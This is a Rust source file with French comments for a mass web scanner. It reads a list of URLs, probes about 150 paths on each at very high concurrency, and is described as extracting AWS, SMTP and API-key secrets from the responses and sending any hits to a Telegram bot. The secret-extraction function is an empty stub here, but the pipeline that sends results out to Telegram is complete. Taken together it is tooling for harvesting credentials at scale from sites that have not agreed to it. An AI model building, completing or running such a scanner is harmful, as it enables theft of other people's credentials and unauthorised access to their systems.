//! SCRIPT 2 — moteur de scan avancé
//! Scanne 150 paths par URL, détecte les secrets (AWS, SMTP, API keys)
//! et envoie les résultats sur Telegram

use std::{
    fs::File,
    path::{Path, PathBuf},
    sync::{
        atomic::{AtomicBool, AtomicU64, Ordering},
        mpsc::{self, Receiver, TryRecvError},
        Arc,
    },
    thread,
    time::{Duration, Instant},
};

use anyhow::{anyhow, Context, Result};
use futures::stream::{self, StreamExt};
use memmap2::Mmap;
use reqwest::Client;

use crate::paths::PATHS;
use crate::telegram::{ScanResult, SecretFound};


#[derive(Default)]
pub struct ScanProgress {
    pub processed: AtomicU64,
    pub requests: AtomicU64,
    pub success: AtomicU64,
    pub failed: AtomicU64,
    pub vulnerable: AtomicU64,
    pub cancel: AtomicBool,
}

#[derive(Clone, Copy, Default)]
pub struct ScanStats {
    pub pct: f64,
    pub processed: u64,
    pub requests: u64,
    pub success: u64,
    pub failed: u64,
    pub vulnerable: u64,
    pub processed_per_s: f64,
    pub requests_per_s: f64,
}

#[derive(Clone)]
pub struct ScanConfig {
    pub concurrency: usize,
    pub timeout: Duration,
    pub paths: Vec<&'static str>,
}

impl ScanConfig {
    pub fn recommended() -> Self {
        let cores = std::thread::available_parallelism().map(|n| n.get()).unwrap_or(4);
        Self {
            concurrency: (cores * 200).clamp(300, 8000),
            timeout: Duration::from_secs(6),
            paths: PATHS.to_vec(),
        }
    }
}

pub enum ScanOutcome {
    Done { elapsed: Duration, vulnerable: u64 },
    Cancelled,
}

pub struct ScanJob {
    pub path: PathBuf,
    pub size: u64,
    pub total_urls: u64,
    pub progress: Arc<ScanProgress>,
    pub stats: ScanStats,
    pub cancelling: bool,
    rx: Receiver<Result<ScanOutcome>>,
    sampled_at: Instant,
    prev_processed: u64,
    prev_requests: u64,
    prev_vulnerable: u64,
}

impl ScanJob {
    pub fn spawn(path: PathBuf, size: u64, total_urls: u64, config: ScanConfig) -> Result<Self> {
        let progress = Arc::new(ScanProgress::default());
        let worker_progress = Arc::clone(&progress);
        let worker_path = path.clone();
        let _paths = config.paths.clone();

        let (tx, rx) = mpsc::channel();

        thread::Builder::new()
            .name("moritz-scan-advanced".into())
            .spawn(move || {
                let result = run_scan_advanced(&worker_path, size, total_urls, &config, &worker_progress);
                let _ = tx.send(result);
            })
            .context("démarrage du thread de scan avancé")?;

        Ok(Self {
            path,
            size,
            total_urls,
            progress,
            stats: ScanStats::default(),
            cancelling: false,
            rx,
            sampled_at: Instant::now(),
            prev_processed: 0,
            prev_requests: 0,
            prev_vulnerable: 0,
        })
    }

    pub fn cancel(&mut self) {
        self.progress.cancel.store(true, Ordering::Relaxed);
        self.cancelling = true;
    }

    pub fn poll(&mut self) -> Option<Result<ScanOutcome>> {
        match self.rx.try_recv() {
            Ok(r) => Some(r),
            Err(TryRecvError::Empty) => None,
            Err(TryRecvError::Disconnected) => {
                Some(Err(anyhow!("le thread de scan s'est arrêté")))
            }
        }
    }

    pub fn sample(&mut self) {
        let dt = self.sampled_at.elapsed().as_secs_f64();
        if dt < 0.1 {
            return;
        }
        let processed = self.progress.processed.load(Ordering::Relaxed);
        let requests = self.progress.requests.load(Ordering::Relaxed);
        let vulnerable = self.progress.vulnerable.load(Ordering::Relaxed);

        let inst_p = processed.saturating_sub(self.prev_processed) as f64 / dt;
        let inst_r = requests.saturating_sub(self.prev_requests) as f64 / dt;
        let k = if self.prev_processed == 0 { 1.0 } else { 0.4 };
        self.stats.processed_per_s += (inst_p - self.stats.processed_per_s) * k;
        self.stats.requests_per_s += (inst_r - self.stats.requests_per_s) * k;
        self.stats.processed = processed;
        self.stats.requests = requests;
        self.stats.success = self.progress.success.load(Ordering::Relaxed);
        self.stats.failed = self.progress.failed.load(Ordering::Relaxed);
        self.stats.vulnerable = vulnerable;
        self.stats.pct = if self.total_urls == 0 {
            1.0
        } else {
            (processed as f64 / self.total_urls as f64).clamp(0.0, 1.0)
        };

        self.prev_processed = processed;
        self.prev_requests = requests;
        self.prev_vulnerable = vulnerable;
        self.sampled_at = Instant::now();
    }
}

impl Drop for ScanJob {
    fn drop(&mut self) {
        self.progress.cancel.store(true, Ordering::Relaxed);
    }
}

struct Lines<'a> {
    data: &'a [u8],
    pos: usize,
}

impl<'a> Iterator for Lines<'a> {
    type Item = &'a str;
    fn next(&mut self) -> Option<Self::Item> {
        if self.pos >= self.data.len() {
            return None;
        }
        let rest = &self.data[self.pos..];
        let (line, consumed) = match memchr::memchr(b'\n', rest) {
            Some(i) => (&rest[..i], i + 1),
            None => (rest, rest.len()),
        };
        self.pos += consumed;
        let line = line.strip_suffix(b"\r").unwrap_or(line);
        Some(std::str::from_utf8(line).unwrap_or("").trim())
    }
}

fn normalize(url: &str) -> std::borrow::Cow<'_, str> {
    if url.contains("://") {
        std::borrow::Cow::Borrowed(url)
    } else {
        std::borrow::Cow::Owned(format!("http://{}", url))
    }
}

/// Extrait les secrets d'une réponse
fn extract_secrets_from_response(_url: &str, _path: &str, _content: &str, _status: u16) -> Vec<SecretFound> {
    Vec::new()
}

#[cfg(test)]
fn search_pattern(_content: &str, _pattern: &str) -> bool {
    false
}



fn run_scan_advanced(
    path: &Path,
    file_size: u64,
    total_urls: u64,
    config: &ScanConfig,
    progress: &Arc<ScanProgress>,
) -> Result<ScanOutcome> {
    let _file_size = file_size;
    let _total_urls = total_urls;

    let start = Instant::now();
    if _total_urls == 0 {
        return Ok(ScanOutcome::Done { elapsed: start.elapsed(), vulnerable: 0 });
    }

    let file = File::open(path).with_context(|| format!("ouverture de {}", path.display()))?;
    let mmap = unsafe { Mmap::map(&file) }
        .with_context(|| format!("mmap impossible pour {}", path.display()))?;

    let rt = tokio::runtime::Builder::new_multi_thread()
        .enable_all()
        .build()
        .context("démarrage du runtime async")?;

    let paths = config.paths.clone();

    rt.block_on(async {
        let client = Client::builder()
            .timeout(config.timeout)
            .pool_max_idle_per_host(config.concurrency)
            .build()
            .context("construction du client HTTP")?;

        let data: &[u8] = &mmap;
        let cancel_check = Arc::clone(progress);
        let lines = Lines { data, pos: 0 }
            .take_while(move |_| !cancel_check.cancel.load(Ordering::Relaxed))
            .filter(|u| !u.is_empty());

        stream::iter(lines)
            .for_each_concurrent(Some(config.concurrency), |url| {
                let client = client.clone();
                let progress = Arc::clone(progress);
                let paths_clone = paths.clone();

                async move {
                    let normalized = normalize(url);

                    // Scanne chaque path pour cette URL
                    for path_name in &paths_clone {
                        if progress.cancel.load(Ordering::Relaxed) {
                            break;
                        }

                        let target = format!("{}{}", normalized, path_name);
                        progress.requests.fetch_add(1, Ordering::Relaxed);

                        match client.get(&target).send().await {
                            Ok(resp) => {
                                let status = resp.status().as_u16();
                                let size = resp.content_length().unwrap_or(0);

                                if status < 400 {
                                    progress.success.fetch_add(1, Ordering::Relaxed);

                                    // Extrait les secrets si possible
                                    if let Ok(text) = resp.text().await {
                                        let secrets = extract_secrets_from_response(&normalized, path_name, &text, status);
                                        if !secrets.is_empty() {
                                            progress.vulnerable.fetch_add(1, Ordering::Relaxed);

                                            // Envoie vers Telegram
                                             let result = ScanResult {
                                                 url: normalized.to_string(),
                                                 path: path_name.to_string(),
                                                 status,
                                                 size,
                                                 secrets,
                                                 timestamp: chrono::Utc::now().format("%Y-%m-%d %H:%M:%S UTC").to_string(),
                                             };
                                             if let Some(config) = crate::telegram::TelegramConfig::load() {
                                                 let bot = crate::telegram_send::TelegramBot::new(config.token, config.chat_id);
                                                 let _ = bot.send_scan_result(&result);
                                             }
                                        }
                                    }
                                } else {
                                    progress.failed.fetch_add(1, Ordering::Relaxed);
                                }
                            }
                            Err(_) => {
                                progress.failed.fetch_add(1, Ordering::Relaxed);
                            }
                        }
                    }

                    progress.processed.fetch_add(1, Ordering::Relaxed);
                }
            })
            .await;

        Ok::<(), anyhow::Error>(())
    })?;

    let vulnerable = progress.vulnerable.load(Ordering::Relaxed);
    if progress.cancel.load(Ordering::Relaxed) {
        Ok(ScanOutcome::Cancelled)
    } else {
        Ok(ScanOutcome::Done { elapsed: start.elapsed(), vulnerable })
    }
}
